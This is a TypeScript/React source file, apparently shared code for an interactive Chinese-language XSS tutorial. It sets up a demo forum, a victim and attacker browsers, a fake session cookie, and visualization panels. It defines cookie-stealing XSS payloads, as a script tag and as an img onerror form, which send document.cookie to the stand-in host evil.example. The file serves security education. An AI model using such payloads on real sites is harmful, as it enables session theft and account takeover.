import type { CodeLang, CodeMark } from '../../components/CodeBlock'
import { IconCode, IconDatabase, IconTerminal } from '../../components/icons'
import { Browser } from '../../real/Browser'
import type { BrowserProps, CookieChip, UrlPart } from '../../real/Browser'
import { CodeLines, DataTable, Raw, Sec, Term, Win } from '../../real/panels'
import type { CodeRow, DbRow, TermLine } from '../../real/panels'
import type { ForumUser } from '../../real/sites'
import type { SceneNode } from '../../scene/Scene'
import './xss.css'

/* ═══════════════════════════════════════════════════════════════
   四堂 XSS 課共用的東西：假資料、角色、常用的視窗。
   ═══════════════════════════════════════════════════════════════ */

/** 示範用的假 cookie（不是任何真實憑證） */
export const COOKIE = 'session=DEMO-7f3a9c21e5'
export const COOKIE_VALUE = 'DEMO-7f3a9c21e5'
export const COOKIE_SHORT = 'session=DEMO-7f3a…'

/** 偷 cookie 的程式：用「載入圖片」的名義，把 cookie 接在網址後面送出去 */
export const STEAL = `new Image().src='https://evil.example/c?'+document.cookie`
export const SCRIPT = `<script>${STEAL}</script>`
export const IMG = `<img src=x onerror="${STEAL}">`

export const FORUM: UrlPart = ['forum.example', 'host']
export const XIAOMEI: ForumUser = { name: '小美' }

export const CHIP_OK: CookieChip = { text: COOKIE_SHORT }
export const CHIP_NONE: CookieChip = { text: '沒有 cookie', state: 'none' }
export const CHIP_READ: CookieChip = { text: COOKIE_SHORT, state: 'read', note: '被讀取' }
export const CHIP_LEAKED: CookieChip = { text: COOKIE_SHORT, state: 'leaked', note: '已外洩' }
export const CHIP_STOLEN: CookieChip = { text: COOKIE_SHORT, state: 'stolen', note: '偷來的' }
export const CHIP_LOCKED: CookieChip = { text: COOKIE_SHORT, state: 'locked', note: 'HttpOnly' }

/** 3D 場上的角色（位置是在中欄裡的比例） */
export const CAST: SceneNode[] = [
  {
    id: 'server',
    kind: 'server',
    name: 'forum.example',
    at: [0.5, 0.3],
    info: '喵喵論壇的伺服器：收到瀏覽器的請求後，組出一頁 HTML 回傳。',
  },
  {
    id: 'db',
    kind: 'database',
    name: '資料庫',
    at: [0.74, 0.2],
    info: '論壇的資料庫：文章、留言都存在這裡。',
  },
  {
    id: 'evil',
    kind: 'evil',
    name: 'evil.example',
    at: [0.5, 0.76],
    info: '攻擊者自己架的主機，專門用來接收偷到的資料。',
  },
]

/* ───────── 常用的視窗 ───────── */

type BrowserOpt = Omit<BrowserProps, 'who' | 'owner'> & { owner?: string }

/** 小美的瀏覽器（預設已登入論壇，帶著 session cookie；cookie 傳 null 可以隱藏） */
export function VictimBrowser({ cookie, ...p }: BrowserOpt) {
  return <Browser who="victim" owner="小美的瀏覽器" cookie={cookie === undefined ? CHIP_OK : cookie} {...p} />
}

/** 攻擊者的瀏覽器（無痕視窗，預設沒有登入） */
export function AttackerBrowser({ cookie, ...p }: BrowserOpt) {
  return <Browser who="attacker" owner="攻擊者的瀏覽器" cookie={cookie === undefined ? CHIP_NONE : cookie} {...p} />
}

export interface RawSpec {
  text: string
  marks?: CodeMark[]
  lang?: CodeLang
}

/** 論壇伺服器的內部：收到什麼請求 → 程式怎麼處理 → 回傳什麼 */
export function ServerPanel({
  file = 'server.js',
  request,
  code,
  response,
  responseLabel = '回傳給瀏覽器的 HTML',
  codeLabel = '伺服器的程式',
  chip = 'forum.example 伺服器',
  requestLabel = '收到的請求',
  portAt = 0.3,
}: {
  file?: string
  /** 標題列右側的名牌（這是哪一台伺服器） */
  chip?: string
  requestLabel?: string
  portAt?: number
  /** null：還在等請求；不傳：這個面板不顯示「收到的請求」那一段 */
  request?: RawSpec | null
  code: (CodeRow | string)[]
  response?: RawSpec | null
  responseLabel?: string
  codeLabel?: string
}) {
  return (
    <Win title={file} icon={<IconCode size={14} />} chip={chip} port="code" portAt={portAt}>
      {request !== undefined && (
        <Sec no={1} label={requestLabel} show={!!request} wait="等待瀏覽器送出請求…" flashKey={request?.text}>
          {request && <Raw text={request.text} marks={request.marks} lang={request.lang ?? 'http'} />}
        </Sec>
      )}
      <Sec no={request !== undefined ? 2 : 1} label={codeLabel}>
        <CodeLines rows={code} />
      </Sec>
      <Sec no={request !== undefined ? 3 : 2} label={responseLabel} show={!!response} wait="還沒有產生回應" grow flashKey={response?.text}>
        {response && <Raw text={response.text} marks={response.marks} lang={response.lang ?? 'html'} />}
      </Sec>
    </Win>
  )
}

/** 攻擊者主機上的終端機：收到的請求會一行一行印出來 */
export function EvilTerminal({ lines = [], portAt = 0.72 }: { lines?: TermLine[]; portAt?: number }) {
  return (
    <Win dark title="終端機" icon={<IconTerminal size={14} />} chip="攻擊者的主機 evil.example" chipTone="pink" port="term" portAt={portAt}>
      <Term lines={[{ text: 'node collect.js', kind: 'cmd' }, { text: '監聽中：https://evil.example  （等待有人送資料來）', kind: 'dim' }, ...lines]} />
    </Win>
  )
}

/** 資料庫裡的留言資料表 */
export function DbPanel({ rows, portAt = 0.5, compact }: { rows: DbRow[]; portAt?: number; compact?: boolean }) {
  return (
    <Win title="comments 資料表" icon={<IconDatabase size={14} />} chip="論壇的資料庫" chipTone="lav" port="dbview" portAt={portAt}>
      <DataTable cols={['id', 'author', 'text']} widths={['11%', '21%', '68%']} rows={rows} compact={compact} />
    </Win>
  )
}

/** 三個角色同時出場時（伺服器 + 資料庫 + 攻擊者主機）的站位 */
export const CAST3: SceneNode[] = [
  { ...CAST[0], at: [0.27, 0.3] },
  { ...CAST[1], at: [0.76, 0.24] },
  { ...CAST[2], at: [0.62, 0.76] },
]
/** 配合 CAST3 的三欄比例（中欄要寬一點） */
export const COLS3: [number, number, number] = [0.45, 0.235, 0.315]

/** 把很長的字串縮短（用在封包標籤） */
export function clip(s: string, n: number): string {
  const chars = Array.from(s)
  return chars.length > n ? `${chars.slice(0, n).join('')}…` : s
}
